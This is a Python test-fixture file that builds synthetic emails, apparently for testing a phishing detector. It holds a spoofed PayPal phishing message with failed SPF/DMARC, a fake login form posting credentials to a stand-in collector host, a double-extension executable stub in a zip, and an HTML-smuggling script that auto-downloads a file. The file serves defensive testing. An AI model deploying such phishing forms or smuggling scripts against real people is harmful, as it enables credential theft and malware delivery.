"""Synthetic test emails built in code (no real malware is stored in the repo)."""
import io
import zipfile
from email.message import EmailMessage

PHISH_FORM_HTML = b"""<!DOCTYPE html><html><head><title>Microsoft Office 365</title></head><body>
<h2>Microsoft OneDrive - Sign in to view document</h2>
<form method="post" action="https://collector.example-kit.top/post.php">
<input type="email" name="u"><input type="password" name="p"><button>Sign in</button></form>
</body></html>"""

SMUGGLING_HTML = b"""<html><body><script>
var b64 = "TVqQAAMAAAAEAAAA"; var bin = atob(b64); var arr = new Uint8Array(bin.length);
for (var i = 0; i < bin.length; i++) { arr[i] = bin.charCodeAt(i); }
var blob = new Blob([arr], {type: 'application/octet-stream'});
var a = document.createElement('a'); a.href = URL.createObjectURL(blob); a.download = 'invoice.iso'; a.click();
</script></body></html>"""


def zip_with(names):
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name in names:
            zf.writestr(name, b"MZ\x90\x00" + b"\x00" * 60)
    return buf.getvalue()


def phishing_eml(with_payload=True) -> bytes:
    msg = EmailMessage()
    # Newest hop first, as on the wire.
    msg["Received"] = ("from mx-relay.victim-corp.com (mx-relay.victim-corp.com [198.51.100.7]) by "
                       "mail.victim-corp.com (Postfix) with ESMTPS id 9A8B7C for <alice@victim-corp.com>; "
                       "Tue, 01 Dec 2026 10:00:09 +0000")
    msg["Received"] = ("from paypa1-secure.xyz (unknown [45.155.205.233]) (using TLSv1.2 with cipher "
                       "ECDHE-RSA-AES256-GCM-SHA384 (256/256 bits)) by mx-relay.victim-corp.com (Postfix) "
                       "with ESMTP id 1F2E3D for <alice@victim-corp.com>; Tue, 01 Dec 2026 10:00:02 +0000")
    msg["Authentication-Results"] = ("mail.victim-corp.com; spf=fail (sender IP is 45.155.205.233) "
                                     "smtp.mailfrom=bounce@paypa1-secure.xyz; dkim=none (message not signed); "
                                     "dmarc=fail action=none header.from=paypa1-secure.xyz")
    msg["Return-Path"] = "<bounce@paypa1-secure.xyz>"
    msg["From"] = '"PayPal Security (service@paypal.com)" <service@paypa1-secure.xyz>'
    msg["Reply-To"] = "paypal.resolution.center@gmail.com"
    msg["To"] = "alice@victim-corp.com"
    msg["Subject"] = "Action required: your account will be suspended"
    msg["Date"] = "Tue, 01 Dec 2026 10:00:00 +0000"
    msg["Message-ID"] = "<abc123@paypa1-secure.xyz>"
    msg["X-Mailer"] = "PHPMailer 6.1.4"
    msg.set_content("Unusual activity detected. Verify your account within 24 hours: "
                    "http://paypa1-secure.xyz/login?session=1\n")
    msg.add_alternative(
        '<html><body><p>Unusual sign-in activity. <a href="http://paypa1-secure.xyz/login">https://www.paypal.com/signin</a>'
        '</p><p><a href="https://nam02.safelinks.protection.outlook.com/?url=https%3A%2F%2Fbit.ly%2F3xYz&data=1">Details</a>'
        '</p><p>Support: <a href="https://www.paypal.com/help">help</a></p></body></html>', subtype="html")
    msg.add_attachment(PHISH_FORM_HTML, maintype="text", subtype="html", filename="Invoice.pdf.html")
    if with_payload:
        msg.add_attachment(zip_with(["docs/statement.pdf.exe"]), maintype="application", subtype="zip",
                           filename="statement.zip")
    return bytes(msg)


def clean_eml() -> bytes:
    msg = EmailMessage()
    msg["Received"] = ("from mail-sor-f41.google.com (mail-sor-f41.google.com [209.85.220.41]) by mx.example.org "
                       "with SMTPS id x1; Wed, 02 Dec 2026 08:15:03 +0000")
    msg["Authentication-Results"] = ("mx.example.org; dkim=pass header.i=@newsletter.example.com header.s=s1 "
                                     "header.d=newsletter.example.com; spf=pass smtp.mailfrom=bounces@example.com; "
                                     "dmarc=pass (p=REJECT) header.from=example.com")
    msg["From"] = "Example Team <news@example.com>"
    msg["To"] = "bob@example.org"
    msg["Subject"] = "Your December product update"
    msg["Date"] = "Wed, 02 Dec 2026 08:15:00 +0000"
    msg["Message-ID"] = "<news-2026-12@example.com>"
    msg.set_content("Hi Bob, here is what's new this month: https://www.example.com/blog/december\n")
    return bytes(msg)


def smuggling_eml() -> bytes:
    msg = EmailMessage()
    msg["From"] = "Accounts <ap@vendor-billing.example>"
    msg["To"] = "finance@victim-corp.com"
    msg["Subject"] = "Remittance"
    msg["Date"] = "Wed, 02 Dec 2026 08:15:00 +0000"
    msg["Message-ID"] = "<1@vendor-billing.example>"
    msg.set_content("See attached remittance.")
    msg.add_attachment(SMUGGLING_HTML, maintype="text", subtype="html", filename="Remittance.html")
    return bytes(msg)
